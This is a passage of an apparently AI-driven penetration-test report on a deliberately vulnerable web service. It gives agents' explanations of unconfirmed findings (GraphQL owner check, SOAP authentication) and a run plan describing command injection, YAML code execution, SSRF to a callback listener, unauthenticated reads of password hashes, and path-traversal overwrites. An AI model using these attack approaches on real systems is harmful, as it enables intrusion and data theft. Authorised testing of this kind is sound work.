<summary>T-037: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-038 sent POST /api/v2/passphrase, answered 200.

**Test agent's explanation** (not proof)

```text
Source confirms noteFindbyId resolver (schema.js:85-87) calls Note.findById(args.id) with no ownership/auth check, matching the finding. However, the access-control proof plan_test for owner-based GraphQL comparison could not be accepted within the remaining tool budget: successive attempts to declare the owner plan (with createNote as preparation and noteFindbyId as the read) were refused for schema reasons (missing fixed.json.query, then change not permitted for a read-only comparison) and the budget was exhausted before a corrected plan could be submitted and executed. No http_request proving cross-identity note disclosure was actually sent/observed at runtime, so there is no runtime evidence (only source code) to cite as proof.
```

**Other observations** (not verified)

```text
src/graphql/schema.js lines 85-87 show noteFindbyId calling Note.findById(args.id) without any comparison of note.user to context.user, consistent with the reported CWE-639 issue.
Repeated plan_test calls for the access-control owner-comparison proof were rejected by the controller for plan-shape reasons before an accepted plan could be obtained; no cross-account GraphQL read was executed.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). Source confirms noteFindbyId resolver (schema.js:85-87) calls Note.findById(args.id) with no comparison to context.user, matching the finding's described defect.
QA interpretation from review 1. Step 11 (open). Repeated plan_test attempts to set up an owner-vs-account-2-vs-unauthenticated runtime comparison for the GraphQL read were refused for schema/argument-form reasons before budget ran out, so no http_request was actually sent to observe cross-identity disclosure.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-060"></a>
<details>
<summary>T-060: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The route requires a raw text/xml request body parsed by bodyParser.text middleware, but the available http_request tool only sends JSON or form-encoded bodies, which an earlier body parser (json/urlencoded) apparently consumes first, leaving req.body as a non-string object and producing a 500 'xml.search is not a function' error before the SOAP/auth logic under test ever runs (steps 6,7,9). No combination of form/json field names produced a parsed XML response, and no tool option exists to set a raw text/plain or application/xml content-type body. Without a successful SOAP call we cannot observe whether the admin-role disclosure occurs without credentials, so the finding cannot be confirmed or refuted; this is a tooling/prerequisite gap rather than a negative result.
```

**Other observations** (not verified)

```text
Route source confirms no authentication/role check exists in code (user-service.js lines 31-54), matching the finding's description, but this was not verified via a successful runtime request due to body-encoding limitations of the available tool.
All attempts (steps 3,5,6,7,9) either were refused by policy or returned identical 500 errors indicating the raw body never reached parseVulnerableXml as a string.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). Sending the XML payload via the available form-encoding mechanism results in req.body being a non-string object, causing 'xml.search is not a function' before reaching the SOAP/auth logic — confirming the tool cannot deliver a raw text/xml body matching the route's bodyParser.text middleware.
QA interpretation from review 1. Step 9 (open). No variation of field naming (body vs xml) or content framing succeeded in producing a string body that parseVulnerableXml could process, leaving the actual authorization behavior of the SOAP handler unobserved.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-016"></a>
<details>
<summary>T-016: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="run-plan"></a>

## Appendix: run plan

Made by the model before the first test. It set the order and gave each test agent a starting point; it is not evidence.

Test the critical command-injection RCE first, then the YAML RCE, then SSRF and the two unauthenticated SOAP/XML-RPC findings together, followed by the unauthenticated IDOR and GraphQL authorization gaps, ending with the path-traversal write test since it requires file-system confirmation.

Shared preparation:

- Obtain a valid bearer token for account-1 (and ideally admin-1's user ID) before testing: T-004, T-007, T-028, T-037, T-016
- Have the callback listener URL ready to supply as a target for server-side requests: T-032, T-040
- Unauthenticated access to /dvwsuserservice and /graphql requires no setup beyond knowing target usernames/IDs: T-040, T-060, T-028, T-038

| Finding | Approach | Needs | After |
| --- | --- | --- | --- |
| T-004 OS command injection in sysinfo route — notes.js:69 | As account-1 with a valid bearer token, GET /api/v2/sysinfo/ with a URL-encoded shell separator plus a benign command (e.g. id) in the :command segment; success if command output or a delay proves execution. | - | - |
| T-007 Remote code execution | As account-1, POST multipart YAML to /api/v2/integrations/supplier-orders/import with a !js/function postImport tag running a benign marker-file write; check the marker file appears server-side to confirm RCE. | marker file location reachable by server process | T-004 |
| T-032 Unauthenticated XML-RPC CheckUptime server-side request forgery — server.js:29 | Unauthenticated, POST /xmlrpc with methodCall dvws.CheckUptime pointing at the callback listener URL; observe listener logs for an inbound request to confirm blind SSRF. | callback listener URL | - |
| T-040 Missing authentication on SOAP user service and XML-RPC routes | Unauthenticated, POST to /dvwsuserservice with a username lookup and separately POST /xmlrpc dvws.CheckUptime with the callback URL; success if either responds without any auth token, confirming missing authentication. | callback listener URL | T-032 |
| T-060 SOAP user directory has no authentication or role check — user-service.js:54 | Unauthenticated, POST /dvwsuserservice with admin-1's username; success if response discloses admin role without any credentials supplied. | - | T-040 |
| T-038 Unauthenticated passphrase lookup by username — passphrase.js:17 | First as account-1, POST /api/v2/passphrase to store a passphrase; then unauthenticated GET /api/v2/passphrase/{account-1's username}; success if passphrase/reminder returned without any token. | account-1 has a stored passphrase | - |
| T-028 GraphQL user lookup has no authentication or owner check — schema.js:78 | Unauthenticated, POST /graphql query userFindbyId with admin-1's user ID; success if username, admin flag, and password-hash field are returned without any valid token. | admin-1's user ID | - |
| T-037 GraphQL note lookup ignores the note owner — schema.js:86 | As account-2 (or unauthenticated), POST /graphql query noteFindbyId with a note ID owned by account-1, including a secret-type note; success if body/owner returned despite no ownership match. | a note owned by account-1, ideally secret-type | T-028 |
| T-016 Path traversal — files.js:81 | As account-1, POST /api/upload with a filename containing ../ and an allowed extension targeting the marker file path; success if the marker file outside the user's upload directory is overwritten. | marker file path outside account-1's upload directory | - |
